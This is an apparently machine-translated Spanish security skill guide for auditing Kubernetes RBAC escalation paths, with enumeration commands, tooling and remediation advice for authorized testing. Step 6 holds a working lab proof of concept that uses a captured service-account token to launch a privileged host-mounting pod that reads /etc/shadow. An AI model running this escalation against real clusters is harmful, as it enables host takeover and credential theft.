---
name: auditoria-kubernetes-rbac-escalacion-de-privilegios
description: >-
  Encuentra roles RBAC sobre-permisivos y caminos de abuso de tokens de cuenta de servicio en un cluster Kubernetes mediante kubectl auth can-i, rbac-police, kubectl-who-can, y rakkess, trazando qué sujetos pueden escalar hacia cluster-admin. Usa cuando revisión quién puede escalar privilegios en un cluster, búsqueda de bindings explotables durante una revisión autorizada, o validación del principio de menos privilegio después de un cambio RBAC. Palabras clave: RBAC, ClusterRoleBinding, token de cuenta de servicio, auth can-i, rbac-police, escalación, bind, impersonate. No usa para diseñar y aplicar RBAC endurecido - usar implementing-rbac-hardening-for-kubernetes.
domain: ciberseguridad
subdomain: seguridad-de-contenedores
tags:
- kubernetes
- rbac
- escalacion-de-privilegios
- cuenta-de-servicio
- menos-privilegio
- kubectl
- control-de-acceso
- caminos-de-ataque
nist_csf:
- PR.AA-05
mitre_attack:
- T1078
---
# Auditoría de RBAC en Kubernetes: Escalación de Privilegios

> **Aviso Legal:** Esta habilidad es para pruebas de seguridad autorizadas y fines educativos solo. Enumerar y ejercitar permisos RBAC afecta la postura de acceso de un cluster residencial. Solo prueba clusters que tú poseas o que estén explícitamente autorizados por escrito para evaluar.

## Descripción general

El control de acceso basado en roles (RBAC, MITRE ATT&CK T1078) en Kubernetes determina qué cada usuario y cuenta de servicio puede hacer mediante reglas de RBAC/`Role`/`ClusterRole`/`RoleBinding`/`ClusterRoleBinding`. Como los trabajos ejecutan con un token de cuenta de servicio montado por defecto, un atacante que comprometa una pod hereda los derechos RBAC de esa cuenta. Las vinculaciones sobre-permisivas convierten una única pod comprometida en una toma del cluster: ciertos verbos y recursos son "equivalentes a cluster-admin" desde el punto de vista RBAC.

Según la guía oficial de "RBAC Good Practices" de Kubernetes y la investigación de Unit 42, los primitivos peligrosos son:

- **`escalate` en roles** — otorga a uno mismo cualquier permiso, incluso aquellos que no se poseen.
- **`bind` en clusterroles** — crea una vinculación con `cluster-admin`.
- **`impersonate` en usuarios/grupos/cuentas de servicio** — actúa como cualquier sujeto incluido en `system:masters`.
- **`create`/`update`/`patch` en `pods`** — programa una pod privilegiada o monta el nodo, escapando al host (T1611).
- **`create` en `pods/exec`, `pods/attach`, `pods/ephemeralcontainers`** — ejecuta código en cualquier pod existente.
- **`get`/`list`/`watch` en `secrets`** — list devuelve todo el contenido de secretos, incluidos otros tokens de cuenta de servicio.
- **`create` en `serviceaccounts/token`** — emite tokens para cuentas más privilegiadas.
- **`update`/`patch` en `validatingwebhookconfigurations`/`mutatingwebhookconfigurations`, `nodes/proxy`, `certificatesigningrequests/approval`** — abuso de admission/CSR hacia cluster-admin.
- **WILDCARDS** (`verbs: ["*"]`, `resources: ["*"]`) — privilegio superimplícito.

Esta habilidad enumera sistemáticamente los permisos efectivos para cada sujeto, mapea qué sujetos poseen estos primitivos de escalación y produce evidencia de remediación. Fuente: Kubernetes RBAC Good Practices; investigación de Unit 42 sobre RBAC en Kubernetes.

## Cuándo usarlo

- durante una evaluación autorizada de seguridad en Kubernetes o prueba de penetración de cluster
- Después de comprometer una pod, para determinar qué permisos tiene su token de cuenta de servicio
- Cuando revisión de desviaciones RBAC antes del lanzamiento a producción
- Cuando validando el principio de menos privilegio después de una migración de plataforma o rollout con Helm

## Requisitos previos

- `kubectl` configurado contra el cluster objetivo (credenciales propias, o un token de cuenta de servicio capturado)
- Acceso de lectura a objetos RBAC (la mayoría de auditorías se ejecutan en contexto de cluster-reader o admin)
- Herramientas de auditoría:
  ```bash
  # rbac-police - find escalation paths (Cymulate)
  curl -L https://github.com/PaloAltoNetworks/rbac-police/releases/latest/download/rbac-police-linux-amd64 -o rbac-police
  chmod +x rbac-police

  # kubectl-who-can - which subjects can perform an action (Aqua)
  kubectl krew install who-can

  # rakkess - access matrix of resources x verbs for the current/another subject
  kubectl krew install access-matrix

  # rbac-lookup - which roles a subject has (FairwindsOps)
  kubectl krew install rbac-lookup
  ```

## Objetivos

- Inventario todos los `Role`, `ClusterRole`, `RoleBinding` y `ClusterRoleBinding` objetos
- Enumerar permisos efectivos por sujeto mediante `kubectl auth can-i --as`
- Identificar sujetos que poseen primitivos equivalentes a admin en RBAC
- Rastrear pods que montan tokens de cuentas de servicio sobre-permisivas
- Demostrar (en un laboratorio) una ruta de escalación end-to-end
- Generar informe con hallazgos priorizados y evidencia de remediación del principio de menos privilegio

## Mapeo de MITRE ATT&CK

| ID de técnica | Nombre | Táctica |
|--------------|------|--------|
| T1078 | Valid cuentas | Evasión / Persistencia / Escalación de Privilegios |
| T1098 | Manipulación de cuenta | Persistencia |
| T1528 | Robo de tokens de acceso de aplicación | Acceso a credenciales |
| T1613 | Descubrimiento de contenedores y recursos | Descubrimiento |
| T1611 | Escape del host | Escalación de Privilegios |

## Flujo de trabajo

### Paso 1: Inventario de Objetos RBAC

```bash
# All roles and bindings, cluster-wide
kubectl get clusterroles,clusterrolebindings -o wide
kubectl get roles,rolebindings --all-namespaces -o wide

# Dump full RBAC for offline analysis
kubectl get clusterroles,clusterrolebindings,roles,rolebindings \
  --all-namespaces -o yaml > rbac-dump.yaml

# Who is bound to cluster-admin?
kubectl get clusterrolebindings -o json | \
  jq -r '.items[] | select(.roleRef.name=="cluster-admin") |
         .metadata.name + " -> " + (.subjects // [] | map(.kind+"/"+.name) | join(","))'
```

### Paso 2: Enumerar Permisos Efectivos por Sujeto

`kubectl auth can-i` es la herramienta autoritativa para comprobar permisos, ya que evalúa el autorizador residencial (RBAC + webhooks). Usa `--as` para impersonar a un sujeto (requiere derechos de impersonación para la identidad auditada).

```bash
# Full access matrix for a service account
kubectl auth can-i --list \
  --as=system:serviceaccount:default:default

# Targeted dangerous-permission probes
kubectl auth can-i create pods --all-namespaces \
  --as=system:serviceaccount:dev:builder
kubectl auth can-i get secrets --all-namespaces \
  --as=system:serviceaccount:dev:builder
kubectl auth can-i create serviceaccounts/token -n kube-system \
  --as=system:serviceaccount:dev:builder
kubectl auth can-i '*' '*' --all-namespaces \
  --as=system:serviceaccount:dev:builder

# rakkess full verb x resource matrix for a subject
kubectl access-matrix --as system:serviceaccount:dev:builder
```

### Paso 3: Buscar los Primitivos de Escalación

```bash
# Who can perform each dangerous action across the cluster?
kubectl who-can create pods
kubectl who-can '*' '*'                      # wildcard god-mode holders
kubectl who-can get secrets
kubectl who-can list secrets
kubectl who-can create pods/exec
kubectl who-can impersonate users
kubectl who-can create serviceaccounts/token
kubectl who-can update clusterrolebindings   # bind-style escalation

# grep the raw dump for escalate/bind/impersonate verbs and wildcards
grep -nE 'escalate|impersonate|"\*"|- bind' rbac-dump.yaml
```

### Paso 4: Ejecutar Análisis Automatizado de Rutas de Escalación con rbac-police

rbac-police evalúa políticas Rego sobre una instantánea del cluster para revelar principios que pueden escalar hacia cluster-admin y el camino exacto.

```bash
# Run all built-in escalation checks (needs a kubeconfig with read access)
./rbac-police eval ./lib/policies/

# Only the privilege-escalation policy, severe findings as JSON
./rbac-police eval ./lib/policies/can_escalate.rego -f json -o findings.json

# Collect a snapshot first (offline analysis / air-gapped review)
./rbac-police collect -o cluster-snapshot.json
./rbac-police eval ./lib/policies/ --collect-results cluster-snapshot.json
```

### Paso 5: Rastrear Pods a Cuentas de Servicio Sobre-Privilegiadas

Un hallazgo solo importa si un trabajo alcanzable monta ese token.

```bash
# Map every pod to its service account
kubectl get pods --all-namespaces \
  -o custom-columns='NS:.metadata.namespace,POD:.metadata.name,SA:.spec.serviceAccountName'

# Find pods that auto-mount tokens (the default) tied to risky SAs
kubectl get pods --all-namespaces -o json | jq -r '
  .items[] | select(.spec.automountServiceAccountToken != false) |
  "\(.metadata.namespace)/\(.metadata.name) -> \(.spec.serviceAccountName // "default")"'

# rbac-lookup: what does that service account actually hold?
kubectl rbac-lookup builder --kind serviceaccount
```

### Paso 6: Demostrar una Ruta de Escalación (Solo en Laboratorio)

Ejemplo: una cuenta de servicio con `create pods` y acceso al nodo puede programar una pod privilegiada que monte el sistema de archivos del host.

```bash
# Using a captured token, target the API server directly
export TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
export APISERVER=https://kubernetes.default.svc

# Confirm the dangerous right
kubectl --token="$TOKEN" --server="$APISERVER" --insecure-skip-tls-verify \
  auth can-i create pods

# Schedule a privileged host-mounting pod (proves node/host takeover)
cat <<'EOF' | kubectl --token="$TOKEN" --server="$APISERVER" \
  --insecure-skip-tls-verify apply -f -
apiVersion: v1
kind: Pod
metadata: {name: escalate-poc, namespace: default}
spec:
  containers:
  - name: x
    image: alpine
    command: ["/bin/sh","-c","cat /host/etc/shadow; sleep 1d"]
    securityContext: {privileged: true}
    volumeMounts: [{name: host, mountPath: /host}]
  volumes: [{name: host, hostPath: {path: /}}]
EOF
kubectl logs escalate-poc   # host /etc/shadow proves escalation
```

### Paso 7: Informar y Remediar

```bash
# Generate a least-privilege-violation summary
kubectl get clusterrolebindings -o json | jq -r '
  .items[] | select(.roleRef.name=="cluster-admin") |
  "FINDING cluster-admin bound to: " +
  ((.subjects // []) | map(.kind+":"+.name) | join(", "))'
```

Remediación: reemplazar wildcards por verbos/recursos explícitos; eliminar `escalate`/`bind`/`impersonate` a menos que sea necesario; establecer `automountServiceAccountToken: false` en trabajos que no llamen a la API; limitar `Role` (espaciado) sobre `ClusterRole` donde sea posible; usar `aggregationRule` con cuidado.

## Herramientas y recursos

| herramienta | Propósito | Fuente |
|------|---------|--------|
| kubectl auth can-i | Comprobación autoritativa de permisos residenciales (`--list`, `--as`) | https://kubernetes.io/docs/reference/access-authn-authz/authorization/ |
| rbac-police | Análisis basado en Rego de rutas de escalación | https://github.com/PaloAltoNetworks/rbac-police |
| kubectl-who-can | Búsqueda inversa: quién puede hacer X | https://github.com/aquasecurity/kubectl-who-can |
| rakkess (access-matrix) | Matriz verbos x recursos por sujeto | https://github.com/corneliusweig/rakkess |
| rbac-lookup | Roles que posee un sujeto | https://github.com/FairwindsOps/rbac-lookup |
| Kubernetes RBAC Good Practices | Lista autoritativa de primitivos de escalación | https://kubernetes.io/docs/concepts/security/rbac-good-practices/ |

## Referencia de Primitivos Peligrosos en RBAC

| Verbo / recurso | ¿Por qué es equivalente a cluster-admin? |
|-----------------|------------------------------------|
| `escalate` en roles | Otorga a uno mismo cualquier permiso |
| `bind` en clusterroles | Vincula a uno mismo con cluster-admin |
| `impersonate` usuarios/grupos | Actúa como sistema:masters |
| `create pods` (+ acceso al nodo) | Pod privilegiada/hostPath -> toma del host |
| `create pods/exec`,`pods/attach` | Ejecuta código en pods existentes |
| `get`/`list` secrets | Lectura de todos los tokens y credenciales |
| `create serviceaccounts/token` | Emite tokens privilegiados |
| `*`/`*` (wildcards) | Privilegio superimplícito |

## Criterios de validación

- [ ] Todos los objetos Role/ClusterRole/Binding inventariados y exportados
- [ ] Lista de sujetos cluster-admin enumerada
- [ ] Permisos efectivos por cuenta de servicio enumerados mediante `auth can-i --list`
- [ ] Todos los poseedores de primitivos peligrosos identificados (escalación/vinculación/impersonación/secrets/pods)
- [ ] Rutas de escalación revisadas con rbac-police
- [ ] Pods que montan tokens mapeados a cuentas de servicio riesgosas
- [ ] Al menos una ruta de escalación demostrada en un laboratorio
- [ ] Informe de hallazgos con evidencia de remediación del principio de menos privilegio generado
- [ ] Todo el testing permaneció dentro del alcance autorizado